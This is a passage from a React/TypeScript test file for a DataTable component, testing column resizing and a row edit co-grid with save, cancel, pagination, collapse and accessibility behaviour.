        { key: 'name', title: 'Name', resizable: true, minWidth: 80 },
      ];
      const { container } = render(
        <DataTable data={testData} columns={columnsWithMin} defaultPageSize={10} onColumnWidthsChange={onColumnWidthsChange} />
      );
      const handle = getHandle(container);
      const headerCell = handle.closest('th')!;
      headerCell.getBoundingClientRect = () => ({
        top: 0, left: 0, right: 100, bottom: 30, width: 100, height: 30, x: 0, y: 0, toJSON: () => {},
      });

      fireEvent.pointerDown(handle, { clientX: 200 });
      fireEvent.pointerMove(window, { clientX: 0 }); // a huge shrink attempt
      fireEvent.pointerUp(window);

      expect(onColumnWidthsChange).toHaveBeenCalledWith({ name: 80 });
    });

    // Regression test for a real bug Gemini's review of this PR (#327)
    // caught: a real pointer-enabled browser dispatches a spec-mandated
    // "compatibility" mouseup synchronously alongside every real pointerup
    // for mouse input, which fired this hook's handleUp (and therefore
    // committed/called onColumnWidthsChange) TWICE per physical drag
    // release. This wasn't (and structurally couldn't be) caught by the
    // two tests above, which only ever fired one event type per gesture --
    // simulating the real duplicate dispatch directly, by firing pointerup
    // twice for one release, is what actually exercises the fix.
    it('regression: does not double-commit when a duplicate release event fires for the same gesture', () => {
      const onColumnWidthsChange = vi.fn();
      const { container } = render(
        <DataTable data={testData} columns={resizableColumns} defaultPageSize={10} onColumnWidthsChange={onColumnWidthsChange} />
      );
      const handle = getHandle(container);
      const headerCell = handle.closest('th')!;
      headerCell.getBoundingClientRect = () => ({
        top: 0, left: 0, right: 150, bottom: 30, width: 150, height: 30, x: 0, y: 0, toJSON: () => {},
      });

      fireEvent.pointerDown(handle, { clientX: 100 });
      fireEvent.pointerMove(window, { clientX: 130 });
      fireEvent.pointerUp(window);
      fireEvent.pointerUp(window); // the real browser's duplicate dispatch, simulated directly

      expect(onColumnWidthsChange).toHaveBeenCalledTimes(1);
      expect(onColumnWidthsChange).toHaveBeenCalledWith({ name: 180 });
    });

    it('Arrow keys resize the focused handle by a fixed step, Shift for a larger step, Home/End for min/max', () => {
      const onColumnWidthsChange = vi.fn();
      const { container } = render(
        <DataTable data={testData} columns={resizableColumns} defaultPageSize={10} onColumnWidthsChange={onColumnWidthsChange} />
      );
      const handle = getHandle(container);
      const headerCell = handle.closest('th')!;
      headerCell.getBoundingClientRect = () => ({
        top: 0, left: 0, right: 100, bottom: 30, width: 100, height: 30, x: 0, y: 0, toJSON: () => {},
      });

      fireEvent.keyDown(handle, { key: 'ArrowRight' });
      expect(onColumnWidthsChange).toHaveBeenLastCalledWith({ name: 110 });

      fireEvent.keyDown(handle, { key: 'ArrowRight', shiftKey: true });
      expect(onColumnWidthsChange).toHaveBeenLastCalledWith({ name: 160 });

      fireEvent.keyDown(handle, { key: 'ArrowLeft' });
      expect(onColumnWidthsChange).toHaveBeenLastCalledWith({ name: 150 });

      fireEvent.keyDown(handle, { key: 'Home' });
      expect(onColumnWidthsChange).toHaveBeenLastCalledWith({ name: 40 });

      fireEvent.keyDown(handle, { key: 'End' });
      expect(onColumnWidthsChange).toHaveBeenLastCalledWith({ name: 800 }); // RESIZE_HANDLE_ARIA_VALUEMAX
    });

    it('a controlled columnWidths value does not self-update -- the rendered width only changes once the consumer re-renders with the new prop', () => {
      const onColumnWidthsChange = vi.fn();
      const { container, rerender } = render(
        <DataTable
          data={testData}
          columns={resizableColumns}
          defaultPageSize={10}
          columnWidths={{ name: 100 }}
          onColumnWidthsChange={onColumnWidthsChange}
        />
      );
      const handle = getHandle(container);
      fireEvent.keyDown(handle, { key: 'ArrowRight' });
      expect(onColumnWidthsChange).toHaveBeenCalledWith({ name: 110 });

      // 'id' has no width (index 0); 'name' is the resizable column (index 1).
      expect(container.querySelectorAll('col')[1].getAttribute('style')).toContain('100px');

      rerender(
        <DataTable
          data={testData}
          columns={resizableColumns}
          defaultPageSize={10}
          columnWidths={{ name: 110 }}
          onColumnWidthsChange={onColumnWidthsChange}
        />
      );
      expect(container.querySelectorAll('col')[1].getAttribute('style')).toContain('110px');
    });

    it('defaultColumnWidths seeds the uncontrolled initial rendered width', () => {
      const { container } = render(
        <DataTable data={testData} columns={resizableColumns} defaultPageSize={10} defaultColumnWidths={{ name: 222 }} />
      );
      expect(container.querySelectorAll('col')[1].getAttribute('style')).toContain('222px');
    });
  });

  describe('row edit mode (issue #545)', () => {
    const editSchema = z.object({ id: z.number(), name: z.string() });
    // 'id' deliberately non-editable -- doubles as the read-only-column test.
    const editColumns: Column<TestItem>[] = [
      { key: 'id', title: 'ID', editable: false },
      { key: 'name', title: 'Name' },
    ];
    const coGrid = (container: HTMLElement) => container.querySelector('[aria-label="Rows being edited"]');
    const nameInput = (container: HTMLElement) => within(coGrid(container) as HTMLElement).getByRole('textbox');
    // Same data-ai-grid-row/col convention as the "grid keyboard navigation"
    // describe block above (row 0 = header, rows 1..N = page-relative body;
    // these test columns have no selection checkbox, so col 0 = 'id'/first
    // trigger column, col 1 = 'name'/second).
    const cellByRowCol = (container: HTMLElement, row: number, col: number): HTMLElement =>
      container.querySelector<HTMLElement>(`[data-ai-grid-row="${row}"][data-ai-grid-col="${col}"]`)!;
    // jsdom's Presence unmounts a row's component synchronously the
    // instant `present` flips false (jsdom reports no real running CSS
    // animation -- the identical, already-documented quirk Toast.test.tsx
    // relies on for its own Presence-based exit). EditCoGridRow's cleanup
    // effect fires on that real unmount regardless of cause, notifying
    // the parent immediately -- so in jsdom the whole co-grid disappears
    // synchronously too, once nothing is left editing; a real browser
    // additionally plays the fade first, then reaches the same end state.
    const rowIsGone = (container: HTMLElement) => coGrid(container) === null;

    it('renders no co-grid when nothing is being edited (uncontrolled default)', () => {
      const { container } = render(
        <DataTable data={testData} columns={editColumns} defaultPageSize={10} rowKey={r => r.id} editable editSchema={editSchema} />
      );
      expect(coGrid(container)).toBeNull();
    });

    it('throws if editable is true without both rowKey and editSchema', () => {
      expect(() => render(<DataTable data={testData} columns={editColumns} editable editSchema={editSchema} />)).toThrow(
        '<DataTable editable> requires both `rowKey` and `editSchema` to be set.'
      );
      expect(() => render(<DataTable data={testData} columns={editColumns} editable rowKey={r => r.id} />)).toThrow(
        '<DataTable editable> requires both `rowKey` and `editSchema` to be set.'
      );
    });

    it('starting a row edit renders the co-grid with that row, the ID column read-only', () => {
      // No built-in trigger UI in this PR (issue #545's PR 1 scope) --
      // drive it the same way a consumer's own column.render would, via
      // CellContext.startEditingRow, exercised through the hook's real
      // render path rather than reaching into internals.
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const { container } = render(
        <DataTable data={testData} columns={triggerColumns} defaultPageSize={10} rowKey={r => r.id} editable editSchema={editSchema} />
      );
      fireEvent.click(within(cellByRowCol(container, 1, 1)).getByText('Edit'));

      expect(coGrid(container)).not.toBeNull();
      // The read-only ID column shows its plain value, not an input.
      expect(within(coGrid(container) as HTMLElement).getByText('1')).toBeInTheDocument();
      expect(within(coGrid(container) as HTMLElement).getAllByRole('textbox')).toHaveLength(1);
    });

    it('a draft survives navigating to a different page and back — the direct regression test for this design', () => {
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const { container } = render(
        <DataTable data={testData} columns={triggerColumns} defaultPageSize={10} rowKey={r => r.id} editable editSchema={editSchema} />
      );
      fireEvent.click(within(cellByRowCol(container, 1, 1)).getByText('Edit'));
      fireEvent.change(nameInput(container), { target: { value: 'Edited Draft' } });
      expect(nameInput(container)).toHaveValue('Edited Draft');

      fireEvent.click(screen.getByLabelText('Next page'));
      // The co-grid is structurally decoupled from pagination -- it never
      // unmounted, so the draft is simply still there, not "restored".
      expect(coGrid(container)).not.toBeNull();
      expect(nameInput(container)).toHaveValue('Edited Draft');

      fireEvent.click(screen.getByLabelText('Previous page'));
      expect(nameInput(container)).toHaveValue('Edited Draft');
    });

    it('Save calls onRowEditSave and emits datatable:row_edit_saved with the schema-parsed value, then removes the co-grid row', () => {
      // z.coerce.number() means the schema's parsed OUTPUT type (qty:
      // number) differs from the raw record's own type (qty: string, as
      // typed by the DOM) -- the same real distinction Form.test.tsx's own
      // "onSubmit receives parsed output" regression exercises. DataTable's
      // `editSchema?: ZodType<T>` reuses the same `T` as `data: T[]`, which
      // assumes the schema's output shape equals the raw record shape; a
      // coercing field breaks that assumption at the type level even
      // though the runtime behavior (asserted below) is correct -- a real,
      // minor rough edge worth a cast here rather than a redesign.
      const numericSchema = z.object({ id: z.number(), name: z.string(), qty: z.coerce.number() });
      interface QtyItem { id: number; name: string; qty: string }
      const qtyData: QtyItem[] = [{ id: 1, name: 'Widget', qty: '5' }];
      const qtyColumns: Column<QtyItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', editable: false },
        { key: 'qty', title: 'Qty', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const onRowEditSave = vi.fn();
      const savedFn = vi.fn();
      const unsub = aiBus.on('datatable:row_edit_saved', savedFn);
      const { container } = render(
        <DataTable
          id="qty-table"
          data={qtyData}
          columns={qtyColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          editable
          editSchema={numericSchema as unknown as z.ZodType<QtyItem>}
          onRowEditSave={onRowEditSave}
        />
      );
      fireEvent.click(within(cellByRowCol(container, 1, 2)).getByText('Edit'));
      const input = within(coGrid(container) as HTMLElement).getAllByRole('textbox')[0];
      fireEvent.change(input, { target: { value: '42' } });
      fireEvent.click(within(coGrid(container) as HTMLElement).getByRole('button', { name: 'Save' }));

      // The schema's own parsed output -- a real number, not the raw '42' string.
      expect(onRowEditSave).toHaveBeenCalledWith(qtyData[0], 0, { id: 1, name: 'Widget', qty: 42 });
      expect(savedFn).toHaveBeenLastCalledWith({ id: 'qty-table', key: '1', index: 0, values: { id: 1, name: 'Widget', qty: 42 } });
      expect(rowIsGone(container)).toBe(true);
      unsub();
    });

    it('Cancel calls onRowEditCancel, emits datatable:row_edit_cancelled, and discards the draft without calling onRowEditSave', () => {
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const onRowEditSave = vi.fn();
      const onRowEditCancel = vi.fn();
      const cancelledFn = vi.fn();
      const unsub = aiBus.on('datatable:row_edit_cancelled', cancelledFn);
      const { container } = render(
        <DataTable
          id="cancel-table"
          data={testData}
          columns={triggerColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          editable
          editSchema={editSchema}
          onRowEditSave={onRowEditSave}
          onRowEditCancel={onRowEditCancel}
        />
      );
      fireEvent.click(within(cellByRowCol(container, 1, 1)).getByText('Edit'));
      fireEvent.change(nameInput(container), { target: { value: 'Should be discarded' } });
      fireEvent.click(within(coGrid(container) as HTMLElement).getByRole('button', { name: 'Cancel' }));

      expect(onRowEditCancel).toHaveBeenCalledWith(testData[0], 0);
      expect(cancelledFn).toHaveBeenLastCalledWith({ id: 'cancel-table', key: '1', index: 0 });
      expect(onRowEditSave).not.toHaveBeenCalled();
      expect(rowIsGone(container)).toBe(true);
      unsub();
    });

    it('maxEditingRows caps how many rows the co-grid renders, regardless of how the set got that large', () => {
      // Uncontrolled path: startEditingRow refuses to grow the set past the cap.
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const { container } = render(
        <DataTable data={testData} columns={triggerColumns} defaultPageSize={10} rowKey={r => r.id} editable editSchema={editSchema} maxEditingRows={2} />
      );
      // The 3rd click intentionally hits the cap -- a real, expected
      // dev-mode console.warn, scoped per AGENTS.md's "act() warnings are
      // not noise" section rather than left to fail the global unexpected-
      // console-output guard.
      const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => {});
      for (let i = 1; i <= 3; i++) {
        fireEvent.click(within(cellByRowCol(container, i, 1)).getByText('Edit'));
      }
      warnSpy.mockRestore();
      // The hook's own add-gate refuses to grow editingKeySet past the cap
      // in the first place -- so there's nothing to "truncate" at render
      // time here (the truncation notice only applies to the controlled-
      // bypass case below, where the SET itself can exceed the cap).
      expect(within(coGrid(container) as HTMLElement).getAllByRole('textbox')).toHaveLength(2);
      expect(screen.queryByText(/rows being edited/)).toBeNull();

      // Controlled-prop bypass: even a huge editingKeys array directly only
      // ever renders the cap's worth of rows -- the real gap this exists
      // to close, since a controlled prop skips startEditingRow entirely.
      // Also intentionally triggers the dev-mode warning (via the hook's
      // own useEffect), scoped the same way.
      const hugeKeys = testData.map(r => String(r.id));
      const warnSpy2 = vi.spyOn(console, 'warn').mockImplementation(() => {});
      const { container: c2 } = render(
        <DataTable
          data={testData}
          columns={triggerColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          editable
          editSchema={editSchema}
          maxEditingRows={5}
          editingKeys={hugeKeys}
        />
      );
      warnSpy2.mockRestore();
      expect(within(coGrid(c2) as HTMLElement).getAllByRole('textbox')).toHaveLength(5);
      expect(within(c2).getByText(`Showing 5 of ${hugeKeys.length} rows being edited`, { exact: false })).toBeInTheDocument();
    });

    it('emits datatable:row_edit_started when a row enters edit mode', () => {
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const startedFn = vi.fn();
      const unsub = aiBus.on('datatable:row_edit_started', startedFn);
      const { container } = render(
        <DataTable id="started-table" data={testData} columns={triggerColumns} defaultPageSize={10} rowKey={r => r.id} editable editSchema={editSchema} />
      );
      fireEvent.click(within(cellByRowCol(container, 1, 1)).getByText('Edit'));
      expect(startedFn).toHaveBeenLastCalledWith({ id: 'started-table', key: '1', index: 0 });
      unsub();
    });

    it('supports controlled editingKeys, calling onEditingKeysChange instead of managing its own state', () => {
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const onEditingKeysChange = vi.fn();
      const { container, rerender } = render(
        <DataTable
          data={testData}
          columns={triggerColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          editable
          editSchema={editSchema}
          editingKeys={[]}
          onEditingKeysChange={onEditingKeysChange}
        />
      );
      fireEvent.click(within(cellByRowCol(container, 1, 1)).getByText('Edit'));
      expect(onEditingKeysChange).toHaveBeenCalledWith(['1']);
      // Parent hasn't re-rendered with the new keys yet -- still no co-grid.
      expect(coGrid(container)).toBeNull();

      rerender(
        <DataTable
          data={testData}
          columns={triggerColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          editable
          editSchema={editSchema}
          editingKeys={['1']}
          onEditingKeysChange={onEditingKeysChange}
        />
      );
      expect(coGrid(container)).not.toBeNull();
    });

    it('createPermissiveTableSchema builds an all-string-boxes schema from a sample record', () => {
      const schema = createPermissiveTableSchema({ id: 1, name: 'Widget', active: true, extra: null as any });
      const result = schema.safeParse({ id: 2, name: 'Gadget', active: false, extra: 'anything' });
      expect(result.success).toBe(true);
      expect(() => schema.parse({ id: 'not a number', name: 'x', active: true, extra: null })).toThrow();
    });

    it('createPermissiveTableSchema does not crash on undefined/null (the real data[0]-while-loading case)', () => {
      expect(() => createPermissiveTableSchema(undefined)).not.toThrow();
      expect(() => createPermissiveTableSchema(null)).not.toThrow();
      expect(createPermissiveTableSchema(undefined).safeParse({}).success).toBe(true);
    });

    it('editing a row does not change the main grid row rendering beyond a cosmetic indicator (same itemHeight)', () => {
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const { container } = render(
        <DataTable data={testData} columns={triggerColumns} defaultPageSize={10} rowKey={r => r.id} itemHeight={44} editable editSchema={editSchema} />
      );
      const row = cellByRowCol(container, 1, 1).closest('tr')!;
      const heightBefore = row.style.height;
      fireEvent.click(within(cellByRowCol(container, 1, 1)).getByText('Edit'));
      expect(row.style.height).toBe(heightBefore);
      // Still exactly one <tr> for this row -- no colSpan swap to a single spanning cell.
      expect(row.querySelectorAll('td')).toHaveLength(2);
    });

    it('the pairing highlight appears on both the main-grid row and its co-grid row while the record is on the current page, and drops from the still-present co-grid row once it is not', () => {
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const { container } = render(
        <DataTable id="pairing-table" data={testData} columns={triggerColumns} defaultPageSize={10} rowKey={r => r.id} editable editSchema={editSchema} />
      );
      fireEvent.click(within(cellByRowCol(container, 1, 1)).getByText('Edit'));

      // Main grid: row 1 (id=1) is on the current page -- paired, so it gets
      // the thicker 0.1875rem cap instead of plain editing's 0.125rem one.
      expect(cellByRowCol(container, 1, 0).style.boxShadow).toContain('0.1875rem');

      // Co-grid: same row, same pairing -- its own distinct left-accent shadow.
      const coGridRowShadow = () => (container.querySelector('#pairing-table-edit-1')!.firstElementChild!.firstElementChild as HTMLElement).style.boxShadow;
      expect(coGridRowShadow()).toContain('0.25rem');

      fireEvent.click(screen.getByLabelText('Next page'));

      // Still on the co-grid (decoupled from pagination, per the "draft
      // survives" test above) -- but no longer paired with anything on the
      // now-visible page 2, so the pairing shadow drops to 'none'.
      expect(coGridRowShadow()).toBe('none');
    });

    it('the co-grid collapse toggle hides its rendering via CSS only (never unmounting it), and shows a count badge while collapsed', () => {
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const { container } = render(
        <DataTable data={testData} columns={triggerColumns} defaultPageSize={10} rowKey={r => r.id} editable editSchema={editSchema} />
      );
      // No toggle at all while nothing is being edited -- nothing to collapse.
      expect(screen.queryByRole('button', { name: 'Hide editing' })).toBeNull();

      fireEvent.click(within(cellByRowCol(container, 1, 1)).getByText('Edit'));
      const draftInput = within(coGrid(container) as HTMLElement).getByRole('textbox');
      fireEvent.change(draftInput, { target: { value: 'Draft' } });

      const hideToggle = screen.getByRole('button', { name: 'Hide editing' });
      expect(coGrid(container)).not.toHaveStyle({ display: 'none' });
      // Disclosure pattern (aria-expanded/aria-controls), not aria-pressed --
      // this button hides/shows an external region, it doesn't represent its
      // own toggled state (Gemini's PR #571 review, WAI-ARIA APG).
      // aria-pressed paired with an action-describing label that changes
      // ("Show editing"/"Hide editing") is a real, contradictory-announcement
      // bug, not just a style preference.
      expect(hideToggle).toHaveAttribute('aria-expanded', 'true');
      expect(hideToggle).toHaveAttribute('aria-controls', coGrid(container)!.id);
      expect(hideToggle).not.toHaveAttribute('aria-pressed');

      fireEvent.click(hideToggle);

      // Hidden via CSS...
      expect(coGrid(container)).toHaveStyle({ display: 'none' });
      // ...but still MOUNTED underneath -- the draft is untouched, not
      // discarded, and editingKeySet was never cleared (queried directly on
      // the DOM here, not via getByRole, since a hidden region's contents
      // are correctly excluded from the accessibility tree).
      expect((coGrid(container) as HTMLElement).querySelector('input')).toHaveValue('Draft');

      // The toggle itself carries a count badge while collapsed.
      const showToggle = screen.getByRole('button', { name: /Show editing/ });
      expect(within(showToggle).getByText('1')).toBeInTheDocument();

      fireEvent.click(showToggle);
      expect(coGrid(container)).not.toHaveStyle({ display: 'none' });
      expect(screen.getByRole('button', { name: 'Hide editing' })).toBeInTheDocument();
    });

    it('issue #584: the toggle is icon-only with an always-visible count badge, identical content in both states, so it never renders a different size expanded vs. collapsed', () => {
      // The original bug: the badge was only ever mounted while collapsed
      // (`trailingIcon={isCoGridCollapsed ? <Badge>... : undefined}`), so
      // this Button's own content-driven height/width genuinely differed
      // between the two states, and UIGroup's `align-items: stretch` then
      // stretched the whole toolbar row (including the density
      // ToggleGroup) to match. Direct feedback asked for something more
      // compact besides: the toggle now carries no visible text label at
      // all (its accessible name moved to `aria-label`) and always renders
      // the same chevron-icon + badge shape in both states -- there's
      // nothing left that COULD differ in size between them. jsdom has no
      // real layout engine (AGENTS.md), so this asserts the DOM shape the
      // fix relies on, not pixel geometry (verified separately, in a real
      // browser, for the PR).
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const { container } = render(
        <DataTable data={testData} columns={triggerColumns} defaultPageSize={10} rowKey={r => r.id} editable editSchema={editSchema} />
      );
      fireEvent.click(within(cellByRowCol(container, 1, 1)).getByText('Edit'));

      // Expanded: accessible name is still "Hide editing" (via aria-label,
      // since there's no visible text left to derive it from), and the
      // count badge is already visible.
      const hideToggle = screen.getByRole('button', { name: 'Hide editing' });
      expect(within(hideToggle).getByText('1')).toBeVisible();

      fireEvent.click(hideToggle);

      // Collapsed: same badge, same visibility -- nothing about its
      // presence changed, only the toggle's own accessible name/action.
      const showToggle = screen.getByRole('button', { name: 'Show editing' });
      expect(within(showToggle).getByText('1')).toBeVisible();
    });

    it('regression (Gemini, PR #571): collapsing, then finishing every edit, does not leave a LATER unrelated edit stuck hidden behind a stale collapse flag', () => {
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const { container } = render(
        <DataTable data={testData} columns={triggerColumns} defaultPageSize={10} rowKey={r => r.id} editable editSchema={editSchema} />
      );

      // Start editing row 1, collapse the co-grid, then cancel -- editingKeySet
      // drops to zero while isCoGridCollapsed is still true from this session.
      fireEvent.click(within(cellByRowCol(container, 1, 1)).getByText('Edit'));
      fireEvent.click(screen.getByRole('button', { name: 'Hide editing' }));
      expect(coGrid(container)).toHaveStyle({ display: 'none' });
      // Raw DOM query, not getByRole -- the region is display:none while
      // collapsed, and role-based queries correctly exclude hidden elements
      // (the same reason the draft-survives assertion above reads .value
      // directly instead of going through getByRole too).
      const cancelBtn = (coGrid(container) as HTMLElement).querySelector('[aria-label="Cancel"]') as HTMLElement;
      fireEvent.click(cancelBtn);
      // The toggle itself disappears once nothing is being edited -- nothing
      // left to collapse/expand.
      expect(screen.queryByRole('button', { name: /editing/ })).toBeNull();

      // A completely new, later edit -- must show up visibly, not silently
      // stay hidden behind the PREVIOUS session's stale collapsed=true.
      fireEvent.click(within(cellByRowCol(container, 2, 1)).getByText('Edit'));
      expect(coGrid(container)).not.toHaveStyle({ display: 'none' });
      expect(screen.getByRole('button', { name: 'Hide editing' })).toBeInTheDocument();
    });

    it("renderBulkActions' actions.startEditingRows adds every selected key to the editing set in one call, leaving selection untouched", () => {
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name' },
      ];
      const { container } = render(
        <DataTable
          data={testData}
          columns={triggerColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          editable
          editSchema={editSchema}
          selectable
          renderBulkActions={(keys, actions) => <button onClick={() => actions.startEditingRows(keys)}>Edit selected</button>}
        />
      );

      fireEvent.click(screen.getByLabelText('Select row 1'));
      fireEvent.click(screen.getByLabelText('Select row 2'));
      fireEvent.click(screen.getByText('Edit selected'));

      expect(within(coGrid(container) as HTMLElement).getAllByRole('textbox')).toHaveLength(2);
      // Selection and editing are independent key-sets -- this batch add
      // never touches selectedKeySet.
      expect(screen.getByLabelText('Select row 1')).toBeChecked();
      expect(screen.getByLabelText('Select row 2')).toBeChecked();
    });

    it('passes the standing axe scan with the edit co-grid expanded', async () => {
      const triggerColumns: Column<TestItem>[] = [
        { key: 'id', title: 'ID', editable: false },
        { key: 'name', title: 'Name', render: ctx => <button onClick={ctx.startEditingRow}>Edit</button> },
      ];
      const { container } = render(
        <DataTable data={testData} columns={triggerColumns} defaultPageSize={10} rowKey={r => r.id} editable editSchema={editSchema} />
      );
      fireEvent.click(within(cellByRowCol(container, 1, 1)).getByText('Edit'));
      expect(coGrid(container)).not.toBeNull();
      expect(await axe(document.body)).toHaveNoViolations();
    });
  });
});
